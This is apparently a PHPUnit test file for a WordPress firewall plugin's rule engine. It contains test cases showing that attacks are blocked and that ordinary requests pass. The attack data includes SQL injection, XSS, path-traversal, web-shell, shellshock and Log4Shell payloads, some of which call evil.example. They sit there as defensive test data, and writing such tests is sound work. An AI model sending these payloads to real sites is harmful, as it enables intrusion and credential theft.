<?php
namespace SWPH\Tests\Unit;

use SWPH\Firewall\BaseRules;
use SWPH\Firewall\Engine;
use SWPH\Firewall\Rule;
use SWPH\Firewall\Snapshot;
use SWPH\Rules\Keys;
use SWPH\Tests\TestCase;

/**
 * The firewall engine, its base rules and the rule compiler.
 */
class FirewallEngineTest extends TestCase {

	private function request( array $get = array(), array $post = array(), array $server = array(), array $cookies = array(), ?string $input = null ): array {
		return Snapshot::build(
			array_merge(
				array(
					'REQUEST_METHOD'  => $post ? 'POST' : 'GET',
					'REQUEST_URI'     => '/',
					'HTTP_USER_AGENT' => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36',
				),
				$server
			),
			$get,
			$post,
			$cookies,
			$input ?? ''
		);
	}

	private function blocked_by( array $request, bool $anon = true ): ?string {
		$result = Engine::check( $request, BaseRules::compiled(), $anon, 1800000000 );
		return $result['block']['rule'] ?? null;
	}

	public function test_every_base_rule_compiles(): void {
		$this->assertCount( count( BaseRules::all() ), BaseRules::compiled() );
	}

	/**
	 * @dataProvider attacks
	 */
	public function test_attacks_are_blocked( array $request, string $rule ): void {
		$this->assertSame( $rule, $this->blocked_by( $request ) );
	}

	public function attacks(): array {
		return array(
			'union select'            => array( $this->request( array( 'id' => '1 UNION ALL SELECT user_login,user_pass FROM wp_users' ) ), 'base-sqli-union' ),
			'union with comments'     => array( $this->request( array( 'id' => '1/**/UnIoN/**/SeLeCt/**/1,2' ) ), 'base-sqli-union' ),
			'double encoded union'    => array( $this->request( array( 'id' => '1%20union%20select%201' ) ), 'base-sqli-union' ),
			'union in cookie'         => array( $this->request( array(), array(), array(), array( 'pref' => "x' union select 1-- " ) ), 'base-sqli-union' ),
			'sleep'                   => array( $this->request( array( 'id' => "1' AND SLEEP(5)-- -" ) ), 'base-sqli-functions' ),
			'benchmark'               => array( $this->request( array( 'id' => '1 or benchmark(10000000,md5(1))' ) ), 'base-sqli-functions' ),
			'into outfile'            => array( $this->request( array( 'q' => "1 into outfile '/var/www/x.php'" ) ), 'base-sqli-functions' ),
			'information_schema'      => array( $this->request( array(), array( 'order' => '(select table_name from information_schema.tables)' ) ), 'base-sqli-schema' ),
			'tautology'               => array( $this->request( array( 'user' => "admin' or '1'='1" ) ), 'base-sqli-tautology' ),
			'script tag in query'     => array( $this->request( array( 's' => '<script>alert(1)</script>' ) ), 'base-xss-tags' ),
			'svg onload'              => array( $this->request( array( 'q' => '<svg/onload=alert(1)>' ) ), 'base-xss-tags' ),
			'encoded entity xss'      => array( $this->request( array( 'q' => '&lt;script&gt;alert(1)&lt;/script&gt;' ) ), 'base-xss-tags' ),
			'javascript url'          => array( $this->request( array( 'redirect_to' => 'javascript:alert(document.cookie)' ) ), 'base-xss-tags' ),
			'script tag in form'      => array( $this->request( array(), array( 'comment' => 'hi <script src=//evil.example/x.js></script>' ) ), 'base-xss-body' ),
			'onerror in form'         => array( $this->request( array(), array( 'name' => '<img src=x onerror=alert(1)>' ) ), 'base-xss-body' ),
			'json body xss'           => array( $this->request( array(), array(), array( 'REQUEST_METHOD' => 'POST', 'CONTENT_TYPE' => 'application/json' ), array(), '{"title":"<script>alert(1)</script>"}' ), 'base-xss-body' ),
			'traversal'               => array( $this->request( array( 'file' => '../../../../wp-config.php' ) ), 'base-traversal' ),
			'etc passwd'              => array( $this->request( array( 'page' => '/etc/passwd' ) ), 'base-traversal' ),
			'windows traversal'       => array( $this->request( array( 'f' => '..\\..\\..\\windows\\win.ini' ) ), 'base-traversal' ),
			'php filter'              => array( $this->request( array( 'page' => 'php://filter/convert.base64-encode/resource=index' ) ), 'base-wrappers' ),
			'phar'                    => array( $this->request( array(), array( 'img' => 'phar:///tmp/x.phar' ) ), 'base-wrappers' ),
			'php code in query'       => array( $this->request( array( 'x' => '<?php system($_GET[c]); ?>' ) ), 'base-php-code' ),
			'eval in cookie'          => array( $this->request( array(), array(), array(), array( 'c' => 'eval(base64_decode("ZWNobyAx"))' ) ), 'base-php-code' ),
			'shellshock'              => array( $this->request( array(), array(), array( 'HTTP_USER_AGENT' => '() { :; }; /bin/bash -c "id"' ) ), 'base-shellshock' ),
			'log4shell'               => array( $this->request( array( 'x' => '${jndi:ldap://evil.example/a}' ) ), 'base-shellshock' ),
			'log4shell obfuscated'    => array( $this->request( array( 'x' => '${${lower:j}ndi:ldap://evil.example/a}' ) ), 'base-shellshock' ),
			'null byte'               => array( $this->request( array( 'file' => "image.jpg\0.php" ) ), 'base-null-crlf' ),
			'header injection'        => array( $this->request( array( 'r' => "x\r\nSet-Cookie: a=b" ) ), 'base-null-crlf' ),
			'sqlmap'                  => array( $this->request( array(), array(), array( 'HTTP_USER_AGENT' => 'sqlmap/1.7.2#stable (https://sqlmap.org)' ) ), 'base-scanners' ),
			'wp-config backup'        => array( $this->request( array(), array(), array( 'REQUEST_URI' => '/wp-config.php.bak' ) ), 'base-probe-files' ),
			'dotenv'                  => array( $this->request( array(), array(), array( 'REQUEST_URI' => '/blog/.env' ) ), 'base-probe-files' ),
			'git'                     => array( $this->request( array(), array(), array( 'REQUEST_URI' => '/.git/' ) ), 'base-probe-files' ),
			'trace'                   => array( $this->request( array(), array(), array( 'REQUEST_METHOD' => 'TRACE' ) ), 'base-methods' ),
			'single column union'     => array( $this->request( array( 'id' => '1 union select user_pass from wp_users' ) ), 'base-sqli-union' ),
			'password-like branch'    => array( $this->request( array( 'f' => array( 'pass' => '1 union select 1,2' ) ) ), 'base-sqli-union' ),
			'pwd branch in json'      => array( $this->request( array(), array(), array( 'REQUEST_METHOD' => 'POST', 'CONTENT_TYPE' => 'application/json' ), array(), '{"data":{"pwd":{"x":"../../../../etc/passwd"}}}' ), 'base-traversal' ),
			'sleep in form'           => array( $this->request( array(), array( 'id' => "1' AND SLEEP(5)-- -" ) ), 'base-sqli-form' ),
			'nested array param'      => array( $this->request( array( 'a' => array( 'b' => array( 'c' => '1 union select 1' ) ) ) ), 'base-sqli-union' ),
		);
	}

	/**
	 * Real requests that must never be blocked, including the false
	 * positives other firewalls are known for.
	 *
	 * @dataProvider normal_requests
	 */
	public function test_normal_requests_pass( array $request ): void {
		$this->assertNull( $this->blocked_by( $request ) );
	}

	public function normal_requests(): array {
		return array(
			'search'                     => array( $this->request( array( 's' => 'how to select a union representative' ) ) ),
			'search with quotes'         => array( $this->request( array( 's' => "O'Brien's \"best\" recipes" ) ) ),
			'search sleep film'          => array( $this->request( array( 's' => 'sleep (2010 film)' ) ) ),
			'search select from users'   => array( $this->request( array( 's' => 'select from our users guide' ) ) ),
			'search 1=1'                 => array( $this->request( array( 's' => 'is 1=1 always true' ) ) ),
			'search script'              => array( $this->request( array( 's' => 'javascript tutorial' ) ) ),
			'search eval'                => array( $this->request( array( 's' => 'eval results' ) ) ),
			'comment with code talk'     => array( $this->request( array(), array( 'comment' => 'Use the onload event and call system() in PHP. Also <b>bold</b> and <a href="https://example.com">links</a>.' ) ) ),
			'comment with javascript'    => array( $this->request( array(), array( 'comment' => 'I love JavaScript: it is fun.' ) ) ),
			'checkout'                   => array( $this->request( array( 'wc-ajax' => 'checkout' ), array( 'billing_first_name' => "D'Arcy", 'billing_address_1' => '12 Union Street, Select Park', 'order_comments' => 'Leave at door; ring 2x' ) ) ),
			'login with a strange password' => array( $this->request( array(), array( 'log' => 'admin', 'pwd' => "' or '1'='1 <script> ../../etc/passwd", 'rememberme' => 'forever' ), array( 'REQUEST_URI' => '/wp-login.php' ) ) ),
			'registration password'      => array( $this->request( array(), array( 'user_login' => 'sam', 'pass1' => 'union select', 'account_password' => '<script>' ) ) ),
			'utm and gclid'              => array( $this->request( array( 'utm_source' => 'newsletter', 'utm_campaign' => 'winter-sale', 'gclid' => 'Cj0KCQiA' ) ) ),
			'relative image path'        => array( $this->request( array( 'img' => '../images/logo.png' ) ) ),
			'url in query'               => array( $this->request( array( 'redirect_to' => 'https://example.com/wp-admin/?a=1' ) ) ),
			'data url text'              => array( $this->request( array( 's' => 'data science jobs' ) ) ),
			'rank math style json'       => array( $this->request( array(), array(), array( 'REQUEST_METHOD' => 'POST', 'CONTENT_TYPE' => 'application/json', 'REQUEST_URI' => '/wp-json/rankmath/v1/updateMeta' ), array(), '{"title":"Union Select Pizza","description":"Best pizza in town"}' ) ),
			'elementor style post'       => array( $this->request( array(), array( 'action' => 'elementor_ajax', 'actions' => '{"save_builder":{"action":"save_builder","data":{"elements":[{"settings":{"title":"Hello"}}]}}}' ) ) ),
			'media search'               => array( $this->request( array(), array( 'action' => 'query-attachments', 'query' => array( 's' => 'logo 2024', 'posts_per_page' => '80' ) ) ) ),
			'googlebot'                  => array( $this->request( array(), array(), array( 'HTTP_USER_AGENT' => 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)' ) ) ),
			'well known'                 => array( $this->request( array(), array(), array( 'REQUEST_URI' => '/.well-known/acme-challenge/abc123' ) ) ),
			'env word in path'           => array( $this->request( array(), array(), array( 'REQUEST_URI' => '/environment/green-energy/' ) ) ),
			'contact form plain english' => array( $this->request( array(), array( '_wpcf7' => '12', 'your-message' => "Hi, I wonder if sleep (or lack of it) matters. And benchmark (2024) results? Or select from the union of both lists; we'd like 1=1 meetings. Into outfile drawers please.", 'your-email' => 'a@example.com' ) ) ),
			'order notes'                => array( $this->request( array(), array( 'order_comments' => "Please don't ring; if sleep(ing) baby. Union St. entrance, select gate 2 from the left.", 'billing_company' => 'Union Select Ltd' ) ) ),
			'elementor form'             => array( $this->request( array(), array( 'action' => 'elementor_pro_forms_send_form', 'form_fields' => array( 'message' => 'Our office (the one on Union Road) is open; select a time & we will call.' ) ) ) ),
			'unicode'                    => array( $this->request( array( 's' => 'café — naïve ☕' ) ) ),
		);
	}

	public function test_generic_rules_skip_logged_in_users(): void {
		$request = $this->request( array(), array( 'content' => '<script>alert(1)</script>' ) );
		$this->assertSame( 'base-xss-body', $this->blocked_by( $request, true ) );
		$this->assertNull( $this->blocked_by( $request, false ) );
	}

	public function test_login_cookie_or_credentials_mark_the_request(): void {
		$this->assertFalse( $this->request()['auth'] );
		$this->assertTrue( $this->request( array(), array(), array(), array( 'wordpress_logged_in_abc' => 'x' ) )['auth'] );
		$this->assertTrue( $this->request( array(), array(), array( 'HTTP_AUTHORIZATION' => 'Basic eDp5' ) )['auth'] );
	}

	public function test_password_fields_are_never_read(): void {
		foreach ( array( 'pwd', 'pass1', 'pass2', 'password', 'user_pass', 'post_password', 'account_password', 'password_1', 'password_current', 'new_password', 'passphrase' ) as $name ) {
			$this->assertTrue( Snapshot::secret( $name ), $name );
		}
		foreach ( array( 'bypass', 'compass', 'passage', 'content', 'pass_through_mode', 'passport_number' ) as $name ) {
			$this->assertFalse( Snapshot::secret( $name ), $name );
		}
	}

	private function feed_rule( array $body, array $over = array() ): array {
		return array_merge(
			array(
				'id'        => 'fw-2027-0001',
				'kind'      => 'firewall',
				'title'     => 'Some plugin: unauthenticated file read',
				'added'     => '2027-01-01',
				'exploited' => false,
				'body'      => $body,
			),
			$over
		);
	}

	public function test_virtual_patch_matches_only_its_endpoint(): void {
		$rule = Rule::compile(
			$this->feed_rule(
				array(
					'users'   => 'all',
					'where'   => array(
						'methods' => array( 'POST' ),
						'path'    => '/wp-admin/admin-ajax\.php$',
						'params'  => array( 'action' => '^acme_download$' ),
					),
					'targets' => array( 'param:file' ),
					'pattern' => '\.php$|\.\.',
				),
				array( 'exploited' => true )
			),
			'feed'
		);
		$this->assertNotNull( $rule );
		$hit = $this->request( array(), array( 'action' => 'acme_download', 'file' => 'wp-config.php' ), array( 'REQUEST_URI' => '/blog/wp-admin/admin-ajax.php' ) );
		$this->assertSame( 'fw-2027-0001', Engine::check( $hit, array( $rule ), false, 1800000000 )['block']['rule'] );

		$other_action = $this->request( array(), array( 'action' => 'other', 'file' => 'wp-config.php' ), array( 'REQUEST_URI' => '/wp-admin/admin-ajax.php' ) );
		$safe_file    = $this->request( array(), array( 'action' => 'acme_download', 'file' => 'report.pdf' ), array( 'REQUEST_URI' => '/wp-admin/admin-ajax.php' ) );
		$get          = $this->request( array( 'action' => 'acme_download', 'file' => 'x.php' ), array(), array( 'REQUEST_URI' => '/wp-admin/admin-ajax.php' ) );
		foreach ( array( $other_action, $safe_file, $get ) as $request ) {
			$this->assertNull( Engine::check( $request, array( $rule ), false, 1800000000 )['block'] );
		}
	}

	public function test_new_feed_rules_only_log_for_a_week_unless_exploited(): void {
		$body    = array(
			'targets' => array( 'query' ),
			'pattern' => 'evil',
		);
		$added   = strtotime( '2027-01-01T00:00:00Z' );
		$request = $this->request( array( 'q' => 'evil' ) );

		$rule   = Rule::compile( $this->feed_rule( $body ), 'feed' );
		$result = Engine::check( $request, array( $rule ), true, $added + 3 * 86400 );
		$this->assertNull( $result['block'] );
		$this->assertSame( 'fw-2027-0001', $result['log'][0]['rule'] );
		$this->assertSame( 'fw-2027-0001', Engine::check( $request, array( $rule ), true, $added + 8 * 86400 )['block']['rule'] );

		$urgent = Rule::compile( $this->feed_rule( $body, array( 'exploited' => true ) ), 'feed' );
		$this->assertSame( 'fw-2027-0001', Engine::check( $request, array( $urgent ), true, $added + 60 )['block']['rule'] );
	}

	public function test_log_action_never_blocks(): void {
		$rule   = Rule::compile( $this->feed_rule( array( 'action' => 'log', 'targets' => array( 'query' ), 'pattern' => 'evil' ), array( 'exploited' => true ) ), 'feed' );
		$result = Engine::check( $this->request( array( 'q' => 'evil' ) ), array( $rule ), true, 1800000000 );
		$this->assertNull( $result['block'] );
		$this->assertCount( 1, $result['log'] );
	}

	/**
	 * @dataProvider bad_rules
	 */
	public function test_bad_rules_are_refused( array $rule ): void {
		$this->assertNull( Rule::compile( $rule, 'feed' ) );
	}

	public function bad_rules(): array {
		$base = array(
			'id'        => 'fw-2027-0002',
			'kind'      => 'firewall',
			'added'     => '2027-01-01',
			'exploited' => false,
		);
		$with = static function ( array $body, array $over = array() ) use ( $base ) {
			return array( array_merge( $base, array( 'body' => $body ), $over ) );
		};
		return array(
			'e modifier'          => $with( array( 'targets' => array( 'query' ), 'pattern' => 'x', 'flags' => 'e' ) ),
			'backtick delimiter'  => $with( array( 'targets' => array( 'query' ), 'pattern' => 'a`e' ) ),
			'broken regex'        => $with( array( 'targets' => array( 'query' ), 'pattern' => '(unclosed' ) ),
			'unknown target'      => $with( array( 'targets' => array( 'files' ), 'pattern' => 'x' ) ),
			'pattern no targets'  => $with( array( 'pattern' => 'x' ) ),
			'matches everything'  => $with( array() ),
			'unknown transform'   => $with( array( 'targets' => array( 'query' ), 'pattern' => 'x', 'transforms' => array( 'base64' ) ) ),
			'unknown method'      => $with( array( 'where' => array( 'methods' => array( 'BREW' ) ) ) ),
			'bad action'          => $with( array( 'action' => 'redirect', 'targets' => array( 'query' ), 'pattern' => 'x' ) ),
			'bad param name'      => $with( array( 'targets' => array( 'param:a b' ), 'pattern' => 'x' ) ),
			'no added date'       => $with( array( 'targets' => array( 'query' ), 'pattern' => 'x' ), array( 'added' => null ) ),
			'bad id'              => $with( array( 'targets' => array( 'query' ), 'pattern' => 'x' ), array( 'id' => '../x' ) ),
			'huge pattern'        => $with( array( 'targets' => array( 'query' ), 'pattern' => str_repeat( 'a', 2001 ) ) ),
		);
	}

	public function test_a_runaway_pattern_is_skipped_not_blocked(): void {
		$rule   = Rule::compile( $this->feed_rule( array( 'targets' => array( 'query' ), 'pattern' => '(a+)+$' ), array( 'exploited' => true ) ), 'feed' );
		$result = Engine::check( $this->request( array( 'q' => str_repeat( 'a', 40 ) . 'b' ) ), array( $rule ), true, 1800000000 );
		$this->assertNull( $result['block'] );
		$this->assertSame( array( 'fw-2027-0001' ), $result['errors'] );
		$this->assertSame( '1000000', ini_get( 'pcre.backtrack_limit' ) );
	}

	public function test_a_runaway_value_does_not_switch_the_rule_off_for_other_values(): void {
		$rule   = Rule::compile( $this->feed_rule( array( 'targets' => array( 'query' ), 'pattern' => '(a+)+$|evil' ), array( 'exploited' => true ) ), 'feed' );
		$result = Engine::check( $this->request( array( 'pad' => str_repeat( 'a', 40 ) . 'b', 'q' => 'evil' ) ), array( $rule ), true, 1800000000 );
		$this->assertSame( 'fw-2027-0001', $result['block']['rule'] );
		$this->assertSame( 'query', $result['block']['target'] );
		$this->assertSame( 'q', $result['block']['name'] );
	}

	public function test_free_and_pro_trust_the_same_keys(): void {
		if ( ! class_exists( '\\SWPH\\Pro\\Rules\\Keys' ) ) {
			$this->markTestSkipped( 'The Pro add-on is not in this repository.' );
		}
		$this->assertSame( \SWPH\Pro\Rules\Keys::PRODUCTION, Keys::PRODUCTION );
		$this->assertSame( \SWPH\Pro\Rules\Feed::PREFIX, \SWPH\Rules\Feed::PREFIX );
	}
}
